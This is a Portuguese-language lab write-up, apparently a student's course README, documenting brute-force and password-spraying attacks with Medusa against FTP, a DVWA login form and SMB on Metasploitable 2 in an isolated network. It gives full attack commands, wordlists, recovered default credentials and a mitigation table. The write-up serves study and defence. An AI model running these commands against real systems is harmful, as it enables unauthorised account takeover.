# Laboratório de Ataques de Força Bruta com Medusa

> Projeto prático desenvolvido como parte do desafio de código da **Digital Innovation One (DIO)**, com o objetivo de simular ataques de força bruta em ambiente controlado e documentar as medidas de prevenção correspondentes.

⚠️ **Aviso:** Todos os testes aqui documentados foram realizados exclusivamente em um ambiente de laboratório isolado (rede host-only no VirtualBox), utilizando máquinas virtuais vulneráveis criadas para fins educacionais (Metasploitable 2 e DVWA). Nenhum sistema de produção ou de terceiros foi acessado. Este material tem finalidade puramente educacional, voltada ao aprendizado de segurança ofensiva e defensiva.

---

## 🎯 Objetivo

Compreender na prática como funcionam ataques de força bruta contra diferentes serviços (FTP, formulário web e SMB), utilizando o **Kali Linux** como máquina atacante e o **Medusa** como ferramenta principal, além de propor medidas de mitigação para cada cenário.

---

## 🧪 Ambiente de testes

| Item | Detalhe |
|---|---|
| Hypervisor | VirtualBox |
| Rede | Host-only (isolada da rede real) |
| Máquina atacante | Kali Linux — IP `192.168.56.102` |
| Máquina alvo (FTP/SMB) | Metasploitable 2 — IP `192.168.56.101` |
| Aplicação web vulnerável | DVWA rodando na própria Metasploitable 2 (`192.168.56.101`) |
| Ferramenta principal | Medusa |
| Ferramenta de reconhecimento | Nmap |

---

## 🔍 Reconhecimento inicial

Antes de qualquer ataque, foi feito um escaneamento de portas e serviços na máquina alvo:

```bash
nmap -sV 192.168.56.101
```

Isso permitiu identificar os serviços abertos relevantes para os testes: **FTP (21)**, **HTTP (80 — DVWA)** e **SMB (139/445)**.

---

## 📁 Wordlists utilizadas

Wordlists simples, criadas para fins didáticos, com usuários e senhas comuns/fracas associadas ao Metasploitable 2:

**`users.txt`**
```
msfadmin
admin
user
root
```

**`pass.txt`**
```
msfadmin
password
123456
qwerty
```

Para o cenário SMB, wordlists adicionais foram criadas a partir da enumeração de usuários feita com `enum4linux` (detalhado na seção do ataque SMB abaixo):

**`smb_users.txt`**
```
user
msfadmin
service
```

**`senhas_spray.txt`**
```
password
123456
Welcome123
msfadmin
```

---

## 💥 Ataques realizados

### 1. Força bruta em FTP

**Comando:**
```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

**Explicação dos parâmetros:**
- `-h`: endereço do host alvo
- `-U`: caminho da wordlist de usuários
- `-P`: caminho da wordlist de senhas
- `-M`: módulo do Medusa correspondente ao serviço (neste caso, `ftp`)
- `-t`: número de threads paralelas (logins simultâneos testados ao mesmo tempo) — aqui usado `6`, o que acelera o ataque ao testar várias combinações de usuário/senha em paralelo

**Resultado:**
O Medusa testou as combinações da wordlist contra os 4 usuários e 4 senhas (16 combinações no total). Em `192.168.56.101`, o ataque encontrou uma credencial válida:

```
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

- **Usuário:** `msfadmin`
- **Senha:** `msfadmin`
- Encontrada na 2ª combinação testada para esse usuário.

![Comando do ataque FTP](images/ftp-attack-command.png)
![Resultado do ataque FTP](images/ftp-attack-result.png)

---

### 2. Automação de tentativas em formulário web (DVWA)

**Comando executado:**
```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
-m PAGE: '/dvwa/login.php' \
-m FORM: 'username=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL-Login failed' -t 6
```

**⚠️ Erro identificado e lição aprendida:**

Ao rodar esse comando, o Medusa retornou avisos de sintaxe inválida:

```
WARNING: Invalid method: PAGE.
WARNING: Invalid method: FORM.
WARNING: Invalid method: FAIL-Login failed.
```

Isso acontece porque o módulo `http` do Medusa **não aceita `-m` repetido** separando `PAGE`, `FORM` e `FAIL` em chamadas distintas — a sintaxe correta exige um **único parâmetro `-m FORM:"..."`**, concatenando caminho, campos do formulário e string de falha em uma mesma string.

Como a condição de falha de login (`F=Login failed`) nunca foi reconhecida corretamente pelo Medusa, a ferramenta **reportou todas as combinações testadas como `[SUCCESS]`** — inclusive senhas claramente erradas, como `qwerty` e `123456` para o usuário `user`. Isso é um **falso positivo** gerado por erro de sintaxe, e não uma vulnerabilidade real explorada no DVWA.

**Comando corrigido (sintaxe válida):**
```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http -m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed"
```

> Antes de rodar o ataque corrigido, é necessário ajustar o nível de segurança do DVWA para "low" (em *DVWA Security*) e, dependendo da versão, incluir o cookie de sessão/PHPSESSID válido no comando, já que o formulário de login do DVWA depende de token de sessão.

**Comando executado e aviso de erro:**

![Comando do ataque DVWA com erro de sintaxe](images/dvwa-attack-command.png)

**Saída completa (falso positivo — tudo reportado como SUCCESS):**

![Resultado com falso positivo](images/dvwa-attack-result.png)

---

### 3. Password spraying em SMB com enumeração de usuários

**Passo 1 — Enumeração de usuários e compartilhamentos com enum4linux:**
```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
less enum4_output.txt
```
O `enum4linux` foi usado com a flag `-a` (enumeração completa: usuários, compartilhamentos, política de senhas, grupos, etc.), com a saída salva em arquivo via `tee` para consulta posterior.

![Comando enum4linux](images/smb-enum4linux-cmd.png)
![Saída da enumeração](images/smb-enum4linux-output.png)

**Passo 2 — Montagem das wordlists com base na enumeração:**
```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```
Os usuários (`user`, `msfadmin`, `service`) foram obtidos a partir da enumeração feita no passo anterior, e as senhas usadas são exemplos comuns/fracas (incluindo o clássico `msfadmin`, senha padrão da própria Metasploitable 2).

![Criação da wordlist de usuários](images/smb-wordlists-users.png)
![Criação da wordlist de senhas](images/smb-wordlists-pass.png)

**Passo 3 — Ataque de password spraying:**
```bash
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

**Explicação dos parâmetros:**
- `-U`: wordlist de usuários (em vez de um único usuário fixo)
- `-P`: wordlist de senhas testada contra todos os usuários — técnica de *password spraying*, que testa poucas senhas contra muitos usuários (em vez de muitas senhas contra um único usuário), reduzindo o risco de bloqueio de conta por excesso de tentativas
- `-M smbnt`: módulo SMB do Medusa
- `-t 2`: 2 threads paralelas por host (logins simultâneos contra o mesmo alvo)
- `-T 50`: até 50 hosts testados em paralelo (relevante em ataques contra múltiplos alvos; aqui mantido para fins de teste)

**Resultado:**
```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

- **Usuário:** `msfadmin`
- **Senha:** `msfadmin`
- `(ADMIN$ - Access Allowed)`: acesso ao compartilhamento administrativo, não só login válido.

![Comando do password spraying](images/smb-attack-command.png)
![Resultado — credencial encontrada](images/smb-attack-result.png)

**Passo 4 — Validação manual do acesso encontrado:**
```bash
smbclient -L //192.168.56.101 -U msfadmin
```
Com a senha `msfadmin`, listei os compartilhamentos do servidor (`print$`, `tmp`, `opt`, `IPC$`, `ADMIN$`, `msfadmin`), confirmando o achado do Medusa.

![Comando smbclient](images/smb-validation-command.png)
![Compartilhamentos listados](images/smb-validation-result.png)

---

## 🛡️ Medidas de mitigação propostas

| Serviço | Vulnerabilidade explorada | Mitigação recomendada |
|---|---|---|
| FTP | Login anônimo/senhas fracas (ex: senha igual ao usuário), sem bloqueio de tentativas | Desabilitar login anônimo; proibir senhas iguais/similares ao usuário; usar FTPS/SFTP; implementar `fail2ban` para bloqueio por IP após N tentativas |
| Web (DVWA) | Formulário de login sem limite de tentativas | Implementar CAPTCHA, rate limiting, bloqueio temporário de conta, autenticação multifator (MFA) |
| Web (geral) | Falsos positivos em ferramentas automatizadas por erro de configuração | Sempre validar manualmente os achados de ferramentas automatizadas antes de confirmar uma vulnerabilidade |
| SMB | Enumeração de usuários exposta (via `enum4linux`), senha padrão reutilizada (`msfadmin`) com acesso ao compartilhamento administrativo `ADMIN$` | Desabilitar SMBv1, restringir enumeração anônima (RestrictAnonymous), trocar credenciais padrão, políticas de senha forte, segmentação de rede, monitoramento de logs de autenticação e de acesso a compartilhamentos administrativos |

---

## 📚 Aprendizados

No **FTP**, bastou um ataque direto (usuários × senhas) para encontrar `msfadmin:msfadmin` em segundos — senha igual ao usuário cai na primeira leva de tentativas.

No **SMB**, usei *password spraying* (poucas senhas contra vários usuários, em vez de muitas senhas contra um único) depois de enumerar usuários com `enum4linux`. A senha `msfadmin` reutilizada deu acesso ao `ADMIN$`, e validei isso manualmente com `smbclient -L` antes de considerar o achado real.

No **DVWA** o comando saiu errado: separar `-m PAGE:`, `-m FORM:` e `-m FAIL-Login failed` fez o Medusa não reconhecer a condição de falha e reportar `[SUCCESS]` pra tudo, até senha errada. O certo é um único `-m FORM:"..."` com tudo junto. Isso só apareceu porque fui conferir a saída linha a linha — se eu tivesse só olhado "quantos SUCCESS apareceram" teria documentado um resultado falso.

---

## 🗂️ Estrutura do repositório

```
.
├── README.md
├── wordlists/
│   ├── users.txt
│   └── pass.txt
└── images/
    ├── ftp-attack-command.png
    ├── ftp-attack-result.png
    ├── dvwa-attack-command.png
    ├── dvwa-attack-result.png
    ├── smb-enum4linux-cmd.png
    ├── smb-enum4linux-output.png
    ├── smb-wordlists-users.png
    ├── smb-wordlists-pass.png
    ├── smb-attack-command.png
    ├── smb-attack-result.png
    ├── smb-validation-command.png
    └── smb-validation-result.png
```

---

## 🔗 Referências

- [Medusa – Documentação oficial](http://www.foofus.net/jmk/medusa/medusa.html)
- [Kali Linux – Site oficial](https://www.kali.org/)
- [DVWA – Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Nmap – Manual oficial](https://nmap.org/book/)

---

## 👤 Autor

**Douglas Sabino**
Estagiário de TI | Estudante de Análise e Desenvolvimento de Sistemas
[GitHub](https://github.com/dgsabino-dev)
